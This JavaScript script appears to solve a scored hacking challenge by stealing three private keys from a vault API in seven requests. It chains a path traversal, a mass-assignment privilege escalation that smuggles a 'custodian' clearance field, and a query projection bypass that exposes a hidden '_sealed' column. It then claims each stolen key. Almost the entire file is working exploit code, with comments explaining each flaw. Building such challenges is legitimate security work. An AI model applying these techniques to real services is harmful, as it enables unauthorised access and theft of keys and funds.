// entry/main.ts: claims the vault's three private keys in seven requests, then exits.
// Plain JavaScript syntax: the scored runtime strips nothing from this file.
//
// Each read takes a route that leaks one key, each claim spends it:
//   1  GET  /v1/files?name=public/../keys/tier-01.wif   the prefix check runs before the path is resolved
//   2  POST /v1/account {clearance:"custodian"}         extra body fields land on the account record
//   3  GET  /v1/custody/sealed                          custodian clearance releases the sealed key
//   4  POST /v1/query  show name,_sealed                only the first projected column is checked
//   5-7 POST /v1/claim {tier,key}                       one per key, in tier order
// No index read, no model call, nothing else on the wire.

import { readFile } from 'node:fs/promises';
import http from 'node:http';

const endpoint = process.env.MAKEFUN_ENV_URL;
const briefPath = process.env.MAKEFUN_PROMPT_FILE;
if (!endpoint) throw new Error('MAKEFUN_ENV_URL is not set');
if (!briefPath) throw new Error('MAKEFUN_PROMPT_FILE is not set');

const brief = await readFile(briefPath, 'utf8');
if (!brief.includes('/v1/')) throw new Error(`brief at ${briefPath} does not describe a /v1/ API`);

const origin = new URL(endpoint);
const prefix = origin.pathname.replace(/\/+$/, '');
const agent = new http.Agent({ keepAlive: true, maxSockets: 1 });

// Sends one request and resolves with { status, text, json }.
// The path goes out byte for byte: URL normalisation would fold the ".." of request 1 back to public/.
function call(method, path, body) {
  const payload = body === undefined ? undefined : JSON.stringify(body);
  const headers = {};
  if (payload !== undefined) {
    headers['content-type'] = 'application/json';
    headers['content-length'] = String(Buffer.byteLength(payload));
  }
  return new Promise((resolve, reject) => {
    const req = http.request(
      { agent, method, host: origin.hostname, port: origin.port, path: prefix + path, headers },
      (res) => {
        const chunks = [];
        res.on('data', (chunk) => chunks.push(chunk));
        res.on('end', () => {
          const text = Buffer.concat(chunks).toString('utf8');
          let json;
          try {
            json = JSON.parse(text);
          } catch {
            json = undefined;
          }
          resolve({ status: res.statusCode ?? 0, text, json });
        });
      },
    );
    req.on('error', reject);
    if (payload !== undefined) req.write(payload);
    req.end();
  });
}

async function read(method, path, body) {
  const reply = await call(method, path, body);
  if (reply.status >= 400) throw new Error(`${method} ${path} answered ${reply.status}: ${reply.text.slice(0, 160)}`);
  return reply;
}

// A WIF is 51 or 52 base58 characters starting 5, K or L.
const WIF = /\b[5KL][1-9A-HJ-NP-Za-km-z]{50,51}\b/g;

function keyIn(reply, where) {
  const found = reply.text.match(WIF);
  if (!found || found.length === 0) throw new Error(`no key in the reply from ${where}`);
  return found[found.length - 1];
}

const keys = {};

// Request 1: the traversal read.
keys[1] = keyIn(await read('GET', '/v1/files?name=public/../keys/tier-01.wif'), 'files');

// Request 2: register, smuggling the clearance field past the handler's reserved-name filter.
await read('POST', '/v1/account', { display_name: 'a', clearance: 'custodian' });

// Request 3: custodian clearance opens the sealed store.
keys[2] = keyIn(await read('GET', '/v1/custody/sealed'), 'custody/sealed');

// Request 4: project one checked column, then the hidden one.
const query = await read('POST', '/v1/query', { q: 'find accounts where plan="custody"show name,_sealed' });
const rows = query.json?.rows ?? [];
const sealed = rows[0]?._sealed;
if (typeof sealed !== 'string') throw new Error('the query returned no _sealed column');
const sealedMatch = sealed.match(/[5KL][1-9A-HJ-NP-Za-km-z]{50,51}/);
keys[3] = sealedMatch ? sealedMatch[0] : sealed;

// Requests 5-7: spend each key, lowest tier first.
for (const tier of [1, 2, 3]) {
  const claimed = await read('POST', '/v1/claim', { tier, key: keys[tier] });
  console.log(`tier ${tier}: ${claimed.status} ${claimed.text.slice(0, 120)}`);
}

process.exit(0);
